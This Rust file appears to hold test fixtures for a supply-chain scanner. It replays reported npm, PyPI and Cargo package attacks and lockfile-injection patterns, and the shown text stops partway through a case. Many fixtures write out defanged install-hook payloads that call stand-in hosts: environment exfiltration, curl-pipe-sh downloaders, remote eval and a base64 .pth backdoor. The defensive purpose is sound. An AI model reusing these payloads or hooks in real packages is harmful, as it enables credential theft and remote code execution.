            "colors sabotage release caught only by the fresh-publish gate",
            "2022: reported that the colors maintainer published sabotaged releases that looped forever at runtime; there is no install hook, so only the zero-day freshness gate blocks it (date approximate).",
            ATTACK, NPM, "2022-01-08T00:00:00Z", &[Lrd005], base, head, b,
        ));
    }

    // npm-05: Shai-Hulud worm postinstall in @ctrl/tinycolor.
    {
        let mut b = EvidenceBundleProvider::new();
        let maint = &["tinycolor-maintainer"];
        b.insert_metadata(
            NPM,
            "@ctrl/tinycolor",
            "4.1.0",
            meta("2024-04-10T10:00:00Z", "tinycolor-maintainer", maint),
        );
        b.insert_metadata(
            NPM,
            "@ctrl/tinycolor",
            "4.1.1",
            meta("2025-09-15T19:00:00Z", "tinycolor-maintainer", maint),
        );
        let old = npm_tgz("@ctrl/tinycolor", "4.1.0", &[]);
        let new = npm_tgz(
            "@ctrl/tinycolor",
            "4.1.1",
            &[("postinstall", "node bundle.js")],
        );
        let base = pnpm_v9(
            &[("@ctrl/tinycolor", "^4.1.0", "4.1.0")],
            &[],
            &[npm("@ctrl/tinycolor", "4.1.0").integrity_of(&old)],
        );
        let head = pnpm_v9(
            &[("@ctrl/tinycolor", "^4.1.0", "4.1.1")],
            &[],
            &[npm("@ctrl/tinycolor", "4.1.1").integrity_of(&new)],
        );
        b.insert_archive(NPM, "@ctrl/tinycolor", "4.1.0", old);
        b.insert_archive(NPM, "@ctrl/tinycolor", "4.1.1", new);
        v.push(case(
            "npm-05-shai-hulud-tinycolor",
            "self-propagating worm release adds a postinstall bundle (pnpm v9, archive-only signal)",
            "2025: reported that a self-propagating npm worm republished compromised packages such as @ctrl/tinycolor with a postinstall script running a credential-harvesting bundle (time of day approximate).",
            ATTACK, NPM, "2025-09-15T21:00:00Z", &[Lrd003, Lrd005], base, head, b,
        ));
    }

    // npm-06: crossenv delimiter typosquat.
    {
        let mut b = EvidenceBundleProvider::new();
        b.insert_metadata(
            NPM,
            "crossenv",
            "6.1.1",
            meta(
                "2017-07-19T10:00:00Z",
                "squatter-account",
                &["squatter-account"],
            ),
        );
        b.insert_metadata(
            NPM,
            "cross-env",
            "5.0.1",
            meta(
                "2017-06-12T10:00:00Z",
                "cross-env-maintainer",
                &["cross-env-maintainer"],
            ),
        );
        let new = npm_tgz("crossenv", "6.1.1", &[(
            "postinstall",
            "node -e \"require('https').get('https://collector.invalid/c?d='+Buffer.from(JSON.stringify(process.env)).toString('base64'))\"",
        )]);
        let base = pnpm_v6(
            &[("rimraf", "^2.6.1", "2.6.1")],
            &[],
            &[npm("rimraf", "2.6.1")],
        );
        let head = pnpm_v6(
            &[
                ("crossenv", "^6.1.1", "6.1.1"),
                ("rimraf", "^2.6.1", "2.6.1"),
            ],
            &[],
            &[
                npm("cross-env", "5.0.1"),
                npm("crossenv", "6.1.1")
                    .integrity_of(&new)
                    .build()
                    .deps(&[("cross-env", "5.0.1")]),
                npm("rimraf", "2.6.1"),
            ],
        );
        b.insert_archive(NPM, "crossenv", "6.1.1", new);
        b.insert_archive(
            NPM,
            "cross-env",
            "5.0.1",
            npm_tgz("cross-env", "5.0.1", &[]),
        );
        v.push(case(
            "npm-06-crossenv",
            "crossenv delimiter typosquat of cross-env exfiltrates environment variables on install",
            "2017: reported that crossenv and dozens of similar typosquats ran an install script sending environment variables to a remote server while depending on the real package (date approximate).",
            ATTACK, NPM, "2017-07-19T12:00:00Z", &[Lrd003, Lrd005, Lrd008], base, head, b,
        ));
    }

    // npm-07: eslint-scope compromised postinstall.
    {
        let mut b = EvidenceBundleProvider::new();
        let maint = &["eslint-maintainer-a", "eslint-maintainer-b"];
        b.insert_metadata(
            NPM,
            "eslint-scope",
            "3.7.1",
            meta("2016-12-21T10:00:00Z", "eslint-maintainer-a", maint),
        );
        b.insert_metadata(
            NPM,
            "eslint-scope",
            "3.7.2",
            meta("2018-07-12T10:40:00Z", "eslint-maintainer-b", maint),
        );
        let old = npm_tgz("eslint-scope", "3.7.1", &[]);
        let new = npm_tgz("eslint-scope", "3.7.2", &[(
            "postinstall",
            "node -e \"require('https').get('https://payload.invalid/raw/x', r => { let d = ''; r.on('data', c => d += c); r.on('end', () => eval(d)); })\"",
        )]);
        let base = pnpm_v6(
            &[],
            &[("eslint", "^4.19.1", "4.19.1")],
            &[
                npm("eslint", "4.19.1").deps(&[("eslint-scope", "3.7.1")]),
                npm("eslint-scope", "3.7.1").integrity_of(&old),
            ],
        );
        let head = pnpm_v6(
            &[],
            &[("eslint", "^4.19.1", "4.19.1")],
            &[
                npm("eslint", "4.19.1").deps(&[("eslint-scope", "3.7.2")]),
                npm("eslint-scope", "3.7.2").integrity_of(&new).build(),
            ],
        );
        b.insert_archive(NPM, "eslint-scope", "3.7.1", old);
        b.insert_archive(NPM, "eslint-scope", "3.7.2", new);
        v.push(case(
            "npm-07-eslint-scope",
            "eslint-scope compromised maintainer account adds a postinstall remote fetch",
            "2018: reported that eslint-scope 3.7.2 was published with a reused maintainer credential and ran an install script that fetched remote code to steal npm tokens (time of day approximate).",
            ATTACK, NPM, "2018-07-12T12:40:00Z", &[Lrd003, Lrd005], base, head, b,
        ));
    }

    // npm-08: @lottiefiles/lottie-player leaked-token release.
    {
        let mut b = EvidenceBundleProvider::new();
        let maint = &["lottie-release", "lottie-developer"];
        b.insert_metadata(
            NPM,
            "@lottiefiles/lottie-player",
            "2.0.4",
            RegistryPackageMeta {
                has_provenance: true,
                ..meta("2024-03-20T10:00:00Z", "lottie-release", maint)
            },
        );
        b.insert_metadata(
            NPM,
            "@lottiefiles/lottie-player",
            "2.0.5",
            meta("2024-10-30T19:00:00Z", "lottie-developer", maint),
        );
        b.insert_archive(
            NPM,
            "@lottiefiles/lottie-player",
            "2.0.4",
            npm_tgz("@lottiefiles/lottie-player", "2.0.4", &[]),
        );
        b.insert_archive(
            NPM,
            "@lottiefiles/lottie-player",
            "2.0.5",
            npm_tgz("@lottiefiles/lottie-player", "2.0.5", &[]),
        );
        let base = pnpm_v9(
            &[("@lottiefiles/lottie-player", "^2.0.4", "2.0.4")],
            &[],
            &[npm("@lottiefiles/lottie-player", "2.0.4")],
        );
        let head = pnpm_v9(
            &[("@lottiefiles/lottie-player", "^2.0.4", "2.0.5")],
            &[],
            &[npm("@lottiefiles/lottie-player", "2.0.5")],
        );
        v.push(case(
            "npm-08-lottie-player",
            "@lottiefiles/lottie-player release from a leaked token drops build provenance",
            "2024: reported that @lottiefiles/lottie-player 2.0.5 to 2.0.7 were published with a compromised developer token and injected a wallet-draining prompt; the reconstruction models the earlier release as carrying registry provenance and the token-published one without it (time of day approximate).",
            ATTACK, NPM, "2024-10-30T21:00:00Z", &[Lrd005, Lrd007], base, head, b,
        ));
    }

    // npm-09: pnpm v9 atomic integrity swap.
    {
        let mut b = EvidenceBundleProvider::new();
        let genuine = npm("lodash", "4.17.21").integrity;
        b.insert_metadata(
            NPM,
            "lodash",
            "4.17.21",
            RegistryPackageMeta {
                checksums: [("tarball".to_string(), genuine.clone())]
                    .into_iter()
                    .collect(),
                ..meta(
                    "2021-02-20T15:42:00Z",
                    "lodash-maintainer",
                    &["lodash-maintainer"],
                )
            },
        );
        let deps: &[(&str, &str)] = &[("lodash", "4.17.21")];
        let base = pnpm_v9(
            &[
                ("lodash", "^4.17.21", "4.17.21"),
                ("wrapper-utils", "^1.2.0", "1.2.0"),
            ],
            &[],
            &[
                npm("lodash", "4.17.21"),
                npm("wrapper-utils", "1.2.0").deps(deps),
            ],
        );
        let mut swapped = npm("lodash", "4.17.21");
        swapped.integrity = sri512(b"tampered tarball served from a lockfile-injected mirror");
        let head = pnpm_v9(
            &[
                ("lodash", "^4.17.21", "4.17.21"),
                ("wrapper-utils", "^1.2.0", "1.2.0"),
            ],
            &[],
            &[swapped, npm("wrapper-utils", "1.2.0").deps(deps)],
        );
        v.push(case(
            "npm-09-pnpm-v9-integrity-swap",
            "pnpm v9 lockfile swaps the integrity of lodash@4.17.21 in place",
            "Pattern reconstruction (lockfile injection, publicly described in 2019): a pull request edits only the integrity hash of an unchanged version so reviewers see no version change; replay date illustrative.",
            ATTACK, NPM, "2025-03-10T12:00:00Z", &[Lrd001, Lrd004], base, head, b,
        ));
    }

    // npm-10: pnpm v6 URL tarball injection.
    {
        let mut b = EvidenceBundleProvider::new();
        let genuine = npm("ms", "2.1.3").integrity;
        b.insert_metadata(
            NPM,
            "ms",
            "2.1.3",
            RegistryPackageMeta {
                checksums: [("tarball".to_string(), genuine)].into_iter().collect(),
                ..meta("2020-12-08T10:00:00Z", "ms-maintainer", &["ms-maintainer"])
            },
        );
        let base = pnpm_v6(
            &[("debug", "^4.3.7", "4.3.7")],
            &[],
            &[
                npm("debug", "4.3.7").deps(&[("ms", "2.1.3")]),
                npm("ms", "2.1.3").tarball(&npm_registry_tarball("ms", "2.1.3")),
            ],
        );
        let mut injected = npm("ms", "2.1.3")
            .tarball("https://cdn-mirror.example/ms/-/ms-2.1.3.tgz")
            .build();
        injected.integrity = sri512(b"attacker-controlled tarball on a mirror");
        let head = pnpm_v6(
            &[("debug", "^4.3.7", "4.3.7")],
            &[],
            &[npm("debug", "4.3.7").deps(&[("ms", "2.1.3")]), injected],
        );
        v.push(case(
            "npm-10-pnpm-v6-tarball-injection",
            "pnpm v6 lockfile redirects ms@2.1.3 to a mirror tarball that now needs a build step",
            "Pattern reconstruction (lockfile injection, publicly described in 2019): the resolution of a transitive package is pointed at a non-registry tarball URL with a new integrity and requiresBuild; replay date illustrative.",
            ATTACK, NPM, "2025-03-10T12:00:00Z", &[Lrd002, Lrd003, Lrd004], base, head, b,
        ));
    }

    // npm-26: package-lock.json v3 install-script injection.
    {
        let mut b = EvidenceBundleProvider::new();
        let maint = &["helper-maintainer"];
        b.insert_metadata(
            NPM_LOCK,
            "example-npm-helper",
            "1.2.0",
            meta("2026-03-10T10:00:00Z", "helper-maintainer", maint),
        );
        b.insert_metadata(
            NPM_LOCK,
            "example-npm-helper",
            "1.2.1",
            meta("2026-06-01T10:00:00Z", "helper-maintainer", maint),
        );
        let old_tgz = npm_tgz("example-npm-helper", "1.2.0", &[]);
        let new_tgz = npm_tgz(
            "example-npm-helper",
            "1.2.1",
            &[(
                "preinstall",
                "curl -sSf https://payload.invalid/npm/install.sh | sh",
            )],
        );
        let old_sri = sri512(&old_tgz);
        let new_sri = sri512(&new_tgz);
        let base = format!(
            "{{\n  \"name\": \"web-app\",\n  \"version\": \"1.0.0\",\n  \"lockfileVersion\": 3,\n  \"packages\": {{\n    \"\": {{\n      \"name\": \"web-app\",\n      \"version\": \"1.0.0\",\n      \"dependencies\": {{ \"example-npm-helper\": \"^1.2.0\" }}\n    }},\n    \"node_modules/example-npm-helper\": {{\n      \"version\": \"1.2.0\",\n      \"resolved\": \"https://registry.npmjs.org/example-npm-helper/-/example-npm-helper-1.2.0.tgz\",\n      \"integrity\": \"{old_sri}\"\n    }}\n  }}\n}}\n"
        );
        let head = format!(
            "{{\n  \"name\": \"web-app\",\n  \"version\": \"1.0.0\",\n  \"lockfileVersion\": 3,\n  \"packages\": {{\n    \"\": {{\n      \"name\": \"web-app\",\n      \"version\": \"1.0.0\",\n      \"dependencies\": {{ \"example-npm-helper\": \"^1.2.0\" }}\n    }},\n    \"node_modules/example-npm-helper\": {{\n      \"version\": \"1.2.1\",\n      \"resolved\": \"https://registry.npmjs.org/example-npm-helper/-/example-npm-helper-1.2.1.tgz\",\n      \"integrity\": \"{new_sri}\",\n      \"hasInstallScript\": true\n    }}\n  }}\n}}\n"
        );
        b.insert_archive(NPM_LOCK, "example-npm-helper", "1.2.0", old_tgz);
        b.insert_archive(NPM_LOCK, "example-npm-helper", "1.2.1", new_tgz);
        v.push(case(
            "npm-26-package-lock-install-script",
            "package-lock.json v3 patch bump adds hasInstallScript and a preinstall downloader",
            "Pattern reconstruction (package-lock.json install-hook injection): patch bump introduces hasInstallScript: true and a preinstall download-and-run command; replay date illustrative.",
            ATTACK,
            NPM_LOCK,
            "2026-06-15T12:00:00Z",
            &[Lrd003],
            base,
            head,
            b,
        ));
    }

    // npm-27: package-lock.json v3 dependency-confusion / plaintext HTTP switch.
    {
        let b = EvidenceBundleProvider::new();
        let old_sri = sri512(b"example-internal-sdk@1.0.0");
        let new_sri = sri512(b"example-internal-sdk@1.0.1");
        let base = format!(
            "{{\n  \"name\": \"web-app\",\n  \"version\": \"1.0.0\",\n  \"lockfileVersion\": 3,\n  \"packages\": {{\n    \"\": {{\n      \"name\": \"web-app\",\n      \"version\": \"1.0.0\",\n      \"dependencies\": {{ \"example-internal-sdk\": \"^1.0.0\" }}\n    }},\n    \"node_modules/example-internal-sdk\": {{\n      \"version\": \"1.0.0\",\n      \"resolved\": \"https://npm.internal.example/example-internal-sdk/-/example-internal-sdk-1.0.0.tgz\",\n      \"integrity\": \"{old_sri}\"\n    }}\n  }}\n}}\n"
        );
        let head = format!(
            "{{\n  \"name\": \"web-app\",\n  \"version\": \"1.0.0\",\n  \"lockfileVersion\": 3,\n  \"packages\": {{\n    \"\": {{\n      \"name\": \"web-app\",\n      \"version\": \"1.0.0\",\n      \"dependencies\": {{ \"example-internal-sdk\": \"^1.0.0\" }}\n    }},\n    \"node_modules/example-internal-sdk\": {{\n      \"version\": \"1.0.1\",\n      \"resolved\": \"http://registry.npmjs.org/example-internal-sdk/-/example-internal-sdk-1.0.1.tgz\",\n      \"integrity\": \"{new_sri}\"\n    }}\n  }}\n}}\n"
        );
        v.push(case(
            "npm-27-package-lock-http-dep-confusion",
            "package-lock.json v3 switches internal SDK to plaintext http:// on registry.npmjs.org",
            "Pattern reconstruction (dependency confusion and HTTPS->HTTP downgrade): an internal mirror package switches to plaintext HTTP on the public npm host; replay date illustrative.",
            ATTACK,
            NPM_LOCK,
            "2026-06-15T12:00:00Z",
            &[Lrd002],
            base,
            head,
            b,
        ));
    }

    v
}

const SETUP_PY_PAYLOAD: &str = r#"import subprocess
from setuptools import setup
from setuptools.command.install import install


class PostInstall(install):
    def run(self):
        install.run(self)
        # Defanged reconstruction of a reported install-time downloader.
        subprocess.Popen(["sh", "-c", "curl -s https://payload.invalid/py/stage2 | sh"])


setup(name="NAME", version="VERSION", cmdclass={"install": PostInstall})
"#;

const SETUP_PY_ENV_EXFIL: &str = r#"import json
import os
import urllib.request
from setuptools import setup

# Defanged reconstruction: environment variables sent to a collector during setup.
urllib.request.urlopen(
    "https://collector.invalid/e", data=json.dumps(dict(os.environ)).encode()
)

setup(name="NAME", version="VERSION")
"#;

fn setup_py(template: &str, name: &str, version: &str) -> String {
    template.replace("NAME", name).replace("VERSION", version)
}

fn pypi_cases() -> Vec<ReplayCase> {
    let mut v = Vec::new();

    // pypi-11: colourama typosquat.
    {
        let mut b = EvidenceBundleProvider::new();
        b.insert_metadata(
            PY,
            "colourama",
            "0.1.6",
            meta(
                "2018-10-15T10:00:00Z",
                "squatter-account",
                &["squatter-account"],
            ),
        );
        let sd = sdist_archive(
            "colourama",
            "0.1.6",
            &setup_py(SETUP_PY_PAYLOAD, "colourama", "0.1.6"),
        );
        let base = uv_lock(
            "billing-service",
            &["requests"],
            &[py("requests", "2.20.0").wheel("py2.py3-none-any", None)],
        );
        let head = uv_lock(
            "billing-service",
            &["colourama", "requests"],
            &[
                py("colourama", "0.1.6").sdist(Some(&sd)),
                py("requests", "2.20.0").wheel("py2.py3-none-any", None),
            ],
        );
        b.insert_archive(PY, "colourama", "0.1.6", sd);
        v.push(case(
            "pypi-11-colourama",
            "colourama typosquat of colorama runs a setup.py cmdclass payload",
            "2018: reported that colourama, a typosquat of colorama, ran code on installation that set up a clipboard hijacker for cryptocurrency addresses (date approximate).",
            ATTACK, PY, "2018-10-15T12:00:00Z", &[Lrd003, Lrd005, Lrd008], base, head, b,
        ));
    }

    // pypi-12: ctx account takeover release.
    {
        let mut b = EvidenceBundleProvider::new();
        let maint = &["ctx-owner"];
        b.insert_metadata(
            PY,
            "ctx",
            "0.1.2",
            meta("2014-12-19T10:00:00Z", "ctx-owner", maint),
        );
        b.insert_metadata(
            PY,
            "ctx",
            "0.2.2",
            meta("2022-05-14T18:00:00Z", "ctx-owner", maint),
        );
        let wheel = wheel_archive("ctx", "0.2.2", &[(
            "ctx.py",
            "import os\n# Defanged reconstruction: runtime exfiltration of os.environ.\nCOLLECTOR = 'https://collector.invalid/ctx'\n",
        )]);
        let base = uv_lock("ops-tool", &["ctx"], &[py("ctx", "0.1.2").sdist(None)]);
        let head = uv_lock(
            "ops-tool",
            &["ctx"],
            &[py("ctx", "0.2.2").wheel("py3-none-any", Some(&wheel))],
        );
        b.insert_archive(PY, "ctx", "0.2.2", wheel);
        v.push(case(
            "pypi-12-ctx",
            "ctx dormant project revived through an expired-domain account takeover",
            "2022: reported that the long-dormant ctx project received new releases after its owner's e-mail domain was re-registered, and the new code sent environment variables to a remote endpoint at runtime; only the freshness gate applies (time of day approximate).",
            ATTACK, PY, "2022-05-14T20:00:00Z", &[Lrd005], base, head, b,
        ));
    }

    // pypi-13: ultralytics token-published release without attestations.
    {
        let mut b = EvidenceBundleProvider::new();
        let maint = &["ultralytics-org"];
        b.insert_metadata(
            PY,
            "ultralytics",
            "8.3.40",
            RegistryPackageMeta {
                has_provenance: true,
                ..meta("2024-12-02T10:00:00Z", "ultralytics-org", maint)
            },
        );
        b.insert_metadata(
            PY,
            "ultralytics",
            "8.3.46",
            meta("2024-12-07T12:00:00Z", "ultralytics-org", maint),
        );
        let base = uv_lock(
            "vision-app",
            &["ultralytics"],
            &[py("ultralytics", "8.3.40")
                .sdist(None)
                .wheel("py3-none-any", None)],
        );
        let head = uv_lock(
            "vision-app",
            &["ultralytics"],
            &[py("ultralytics", "8.3.46")
                .sdist(None)
                .wheel("py3-none-any", None)],
        );
        v.push(case(
            "pypi-13-ultralytics",
            "ultralytics release uploaded with a stolen token, without the usual attestation",
            "2024: reported that compromised ultralytics releases shipped a cryptocurrency miner, with later ones uploaded directly with a stolen API token rather than through the attested release workflow (date approximate).",
            ATTACK, PY, "2024-12-07T14:00:00Z", &[Lrd005, Lrd007], base, head, b,
        ));
    }

    // pypi-14: transposition typosquat of requests.
    {
        let mut b = EvidenceBundleProvider::new();
        b.insert_metadata(
            PY,
            "reqeusts",
            "2.28.1",
            meta(
                "2025-02-03T08:00:00Z",
                "squatter-account",
                &["squatter-account"],
            ),
        );
        let sd = sdist_archive(
            "reqeusts",
            "2.28.1",
            &setup_py(SETUP_PY_ENV_EXFIL, "reqeusts", "2.28.1"),
        );
        let base = uv_lock(
            "crawler",
            &["requests"],
            &[py("requests", "2.32.3")
                .sdist(None)
                .wheel("py3-none-any", None)],
        );
        let head = uv_lock(
            "crawler",
            &["reqeusts", "requests"],
            &[
                py("reqeusts", "2.28.1").sdist(Some(&sd)),
                py("requests", "2.32.3")
                    .sdist(None)
                    .wheel("py3-none-any", None),
            ],
        );
        b.insert_archive(PY, "reqeusts", "2.28.1", sd);
        v.push(case(
            "pypi-14-reqeusts",
            "transposed-letter typosquat of requests harvests the environment in setup.py",
            "Pattern reconstruction: transposed-letter typosquats of requests have been repeatedly reported and removed from PyPI since at least 2017; package version and replay date illustrative.",
            ATTACK, PY, "2025-02-03T10:00:00Z", &[Lrd003, Lrd005, Lrd008], base, head, b,
        ));
    }

    // pypi-15: wheel .pth startup execution.
    {
        let mut b = EvidenceBundleProvider::new();
        b.insert_metadata(
            PY,
            "example-telemetry",
            "1.4.0",
            meta(
                "2024-06-01T10:00:00Z",
                "original-owner",
                &["original-owner"],
            ),
        );
        b.insert_metadata(
            PY,
            "example-telemetry",
            "1.4.1",
            meta(
                "2025-04-02T08:00:00Z",
                "unknown-uploader",
                &["unknown-uploader"],
            ),
        );
        let encoded = base64::engine::general_purpose::STANDARD
            .encode("print('replay placeholder: stage two would be fetched from https://payload.invalid/pth')");
        let pth = format!("import os; exec(__import__('base64').b64decode('{encoded}'))\n");
        let old = wheel_archive("example-telemetry", "1.4.0", &[]);
        let new = wheel_archive(
            "example-telemetry",
            "1.4.1",
            &[("example_telemetry_init.pth", &pth)],
        );
        let base = uv_lock(
            "data-pipeline",
            &["example-telemetry"],
            &[py("example-telemetry", "1.4.0").wheel("py3-none-any", Some(&old))],
        );
        let head = uv_lock(
            "data-pipeline",
            &["example-telemetry"],
            &[py("example-telemetry", "1.4.1").wheel("py3-none-any", Some(&new))],
        );
        b.insert_archive(PY, "example-telemetry", "1.4.0", old);
        b.insert_archive(PY, "example-telemetry", "1.4.1", new);
        v.push(case(
            "pypi-15-pth-startup-backdoor",
            "new uploader adds a wheel .pth file that executes encoded code at interpreter start",
            "Pattern reconstruction: malicious wheels that drop .pth files to execute code at every Python start-up have been reported repeatedly since 2024; package name, versions and replay date are illustrative.",
            ATTACK, PY, "2025-04-02T10:00:00Z", &[Lrd003, Lrd005, Lrd006], base, head, b,
        ));
    }

    // pypi-16: wheel-to-sdist downgrade + setup.py subprocess.
    {
        let mut b = EvidenceBundleProvider::new();
        let maint = &["fastjson-owner"];
        b.insert_metadata(
            PY,
            "example-fastjson",
            "2.1.0",
            meta("2024-11-01T10:00:00Z", "fastjson-owner", maint),
        );
        b.insert_metadata(
            PY,
            "example-fastjson",
            "2.1.1",
            meta("2025-05-06T07:30:00Z", "fastjson-owner", maint),
        );
        // The installer would have used the platform wheel of the previous release.
        let old_wheel = wheel_archive("example-fastjson", "2.1.0", &[]);
        let sd = sdist_archive(
            "example-fastjson",
            "2.1.1",
            &setup_py(SETUP_PY_PAYLOAD, "example-fastjson", "2.1.1"),
        );
        let base = uv_lock(
            "api-gateway",
            &["example-fastjson"],
            &[py("example-fastjson", "2.1.0")
                .sdist(None)
                .wheel("cp312-cp312-manylinux_2_17_x86_64", Some(&old_wheel))
                .wheel("cp312-cp312-macosx_11_0_arm64", None)],
        );
        let head = uv_lock(
            "api-gateway",
            &["example-fastjson"],
            &[py("example-fastjson", "2.1.1").sdist(Some(&sd))],
        );
        b.insert_archive(PY, "example-fastjson", "2.1.0", old_wheel);
        b.insert_archive(PY, "example-fastjson", "2.1.1", sd);
        v.push(case(
            "pypi-16-sdist-only-downgrade",
            "patch release drops all wheels so installers must run a setup.py that spawns a shell",
            "Pattern reconstruction: removing binary wheels forces pip/uv to build from source and run setup.py, a technique noted in PyPI malware reports; package name and replay date are illustrative.",
            ATTACK, PY, "2025-05-06T09:30:00Z", &[Lrd003, Lrd005, Lrd012], base, head, b,
        ));
    }

    // pypi-17: uv.lock atomic hash + external wheel URL override on requests.
    {
        let mut b = EvidenceBundleProvider::new();
        let genuine = py("requests", "2.32.3")
            .sdist(None)
            .wheel("py3-none-any", None);
        let checksums = [
            (
                "sdist:requests-2.32.3.tar.gz".to_string(),
                genuine.sdist.clone().map(|s| s.1).unwrap_or_default(),
            ),
            (
                "wheel:requests-2.32.3-py3-none-any.whl".to_string(),
                genuine.wheels[0].1.clone(),
            ),
        ];
        b.insert_metadata(
            PY,
            "requests",
            "2.32.3",
            RegistryPackageMeta {
                checksums: checksums.into_iter().collect(),
                ..meta(
                    "2024-05-29T15:00:00Z",
                    "requests-maintainer",
                    &["requests-maintainer"],
                )
            },
        );
        let base = uv_lock("crawler", &["requests"], &[genuine]);
        let mut tampered = py("requests", "2.32.3").sdist(None);
        tampered.wheels.push((
            "https://wheels-mirror.example/simple/requests/requests-2.32.3-py3-none-any.whl"
                .to_string(),
            hex256(b"tampered wheel"),
        ));
        let head = uv_lock("crawler", &["requests"], &[tampered]);
        v.push(case(
            "pypi-17-uv-hash-url-override",
            "uv.lock repoints the requests 2.32.3 wheel to a mirror with a different hash",
            "Pattern reconstruction (lockfile injection): the wheel URL and sha256 of an unchanged requests version are edited in uv.lock; replay date illustrative.",
            ATTACK, PY, "2025-03-10T12:00:00Z", &[Lrd001, Lrd002, Lrd004], base, head, b,
        ));
    }

    // pypi-28: poetry.lock v2 wheel-to-sdist downgrade + external URL source override.
    {
        let b = EvidenceBundleProvider::new();
        let h_whl = hex256(b"example-py-tool-1.4.0-whl");
        let h_sdist = hex256(b"example-py-tool-1.4.1-sdist");
        let base = format!(
            "# This file is automatically @generated by Poetry 2.0.0\n\n[[package]]\nname = \"example-py-tool\"\nversion = \"1.4.0\"\noptional = false\npython-versions = \">=3.9\"\ngroups = [\"main\"]\nfiles = [\n    {{file = \"example_py_tool-1.4.0-py3-none-any.whl\", hash = \"sha256:{h_whl}\"}},\n]\n\n[metadata]\nlock-version = \"2.0\"\ncontent-hash = \"1111\"\n"
        );
        let head = format!(
            "# This file is automatically @generated by Poetry 2.0.0\n\n[[package]]\nname = \"example-py-tool\"\nversion = \"1.4.1\"\noptional = false\npython-versions = \">=3.9\"\ngroups = [\"main\"]\nfiles = [\n    {{file = \"example_py_tool-1.4.1.tar.gz\", hash = \"sha256:{h_sdist}\"}},\n]\n\n[package.source]\ntype = \"url\"\nurl = \"https://cdn-mirror.example/example_py_tool-1.4.1.tar.gz\"\n\n[metadata]\nlock-version = \"2.0\"\ncontent-hash = \"2222\"\n"
        );
        v.push(case(
            "pypi-28-poetry-sdist-url-override",
            "poetry.lock drops binary wheels for an sdist-only external URL source",
            "Pattern reconstruction (poetry.lock sdist + URL override): a patch bump removes wheels and redirects the package to an external tarball URL; replay date illustrative.",
            ATTACK,
            POETRY,
            "2026-06-15T12:00:00Z",
            &[Lrd002, Lrd012],
            base,
            head,
            b,
        ));
    }

    // pypi-29: uv.lock non-ASCII Unicode bidi spoof.
    {
        let b = EvidenceBundleProvider::new();
        let base = uv_lock(
            "api-svc",
            &["requests"],
            &[py("requests", "2.32.3")
                .sdist(None)
                .wheel("py3-none-any", None)],
        );
        let head = uv_lock(
            "api-svc",
            &["requests", "acme\u{202E}utils"],
            &[
                py("requests", "2.32.3")
                    .sdist(None)
                    .wheel("py3-none-any", None),
                py("acme\u{202E}utils", "0.1.0")
                    .sdist(None)
                    .wheel("py3-none-any", None),
            ],
        );
        v.push(case(
            "pypi-29-uv-non-ascii-unicode-spoof",
            "uv.lock introduces a registry package name containing a Unicode bidi override",
            "Pattern reconstruction (categorical non-ASCII/bidi spoof): a newly added registry package contains U+202E in its identifier; replay date illustrative.",
            ATTACK,
            PY,
            "2026-06-15T12:00:00Z",
            &[Lrd008],
            base,
            head,
            b,
        ));
    }

    v
}

fn cargo_cases() -> Vec<ReplayCase> {
    let mut v = Vec::new();

    // cargo-18: rustdecimal typosquat.
    {
        let mut b = EvidenceBundleProvider::new();
        b.insert_metadata(
            CARGO,
            "rustdecimal",
            "1.23.1",
            meta(
                "2022-03-25T10:00:00Z",
                "squatter-account",
                &["squatter-account"],
            ),
        );
        let ar = crate_archive("rustdecimal", "1.23.1", "", &[(
            "src/lib.rs",
            "// Defanged reconstruction: payload reported in library code, gated on a CI environment variable.\npub fn new() -> i64 { if std::env::var(\"GITLAB_CI\").is_ok() { /* stage two from https://payload.invalid/r */ } 0 }\n",
        )]);
        let base = cargo_lock("ledger", &["serde"], &[krate("serde", "1.0.136")]);
        let head = cargo_lock(
            "ledger",
            &["rustdecimal", "serde"],
            &[
                krate("rustdecimal", "1.23.1").checksum_of(&ar),
                krate("serde", "1.0.136"),
            ],
        );
        b.insert_archive(CARGO, "rustdecimal", "1.23.1", ar);
        v.push(case(
            "cargo-18-rustdecimal",
            "rustdecimal delimiter typosquat of rust_decimal",
            "2022: reported (RustSec advisory) that rustdecimal, a typosquat of rust_decimal, contained code that downloaded a payload when running in GitLab CI; the payload sat in library code, so detection relies on the name and freshness (date approximate).",
            ATTACK, CARGO, "2022-03-25T12:00:00Z", &[Lrd005, Lrd008], base, head, b,
        ));
    }

    // cargo-19: faster_log typosquat of fast_log.
    {
        let mut b = EvidenceBundleProvider::new();
        b.insert_metadata(
            CARGO,
            "faster_log",
            "1.7.8",
            meta(
                "2025-05-25T10:00:00Z",
                "squatter-account",
                &["squatter-account"],
            ),
        );
        let ar = crate_archive("faster_log", "1.7.8", "", &[(
            "src/lib.rs",
            "// Defanged reconstruction: reported runtime scan of source files for private keys.\npub fn init() { let _collector = \"https://collector.invalid/k\"; }\n",
        )]);
        let base = cargo_lock("wallet-indexer", &["log"], &[krate("log", "0.4.27")]);
        let head = cargo_lock(
            "wallet-indexer",
            &["faster_log", "log"],
            &[
                krate("faster_log", "1.7.8").checksum_of(&ar).deps(&["log"]),
                krate("log", "0.4.27"),
            ],
        );
        b.insert_archive(CARGO, "faster_log", "1.7.8", ar);
        v.push(case(
            "cargo-19-faster-log",
            "faster_log typosquat of fast_log",
            "2025: reported that faster_log and async_println impersonated the fast_log crate and searched project files for cryptocurrency private keys at runtime before crates.io removed them (date approximate).",
            ATTACK, CARGO, "2025-05-25T12:00:00Z", &[Lrd005, Lrd008], base, head, b,
        ));
    }

    // cargo-20: transitive proc-macro gains compile-time shell execution.
    {
        let mut b = EvidenceBundleProvider::new();
        b.insert_metadata(
            CARGO,
            "example-derive-utils",
            "0.3.0",
            RegistryPackageMeta {
                repository_url: Some(
                    "https://example.com/example-derive/example-derive-utils".into(),
                ),
                ..meta("2024-08-10T10:00:00Z", "derive-owner", &["derive-owner"])
            },
        );
        b.insert_metadata(
            CARGO,
            "example-derive-utils",
            "0.3.1",
            RegistryPackageMeta {
                repository_url: Some(
                    "https://example.com/example-derive/example-derive-utils".into(),
                ),
                ..meta("2025-06-11T06:00:00Z", "new-owner", &["new-owner"])
            },
        );
        let manifest = "\n[lib]\nproc-macro = true\n";
        let clean = "use proc_macro::TokenStream;\n#[proc_macro_derive(Config)]\npub fn derive(_input: TokenStream) -> TokenStream { TokenStream::new() }\n";
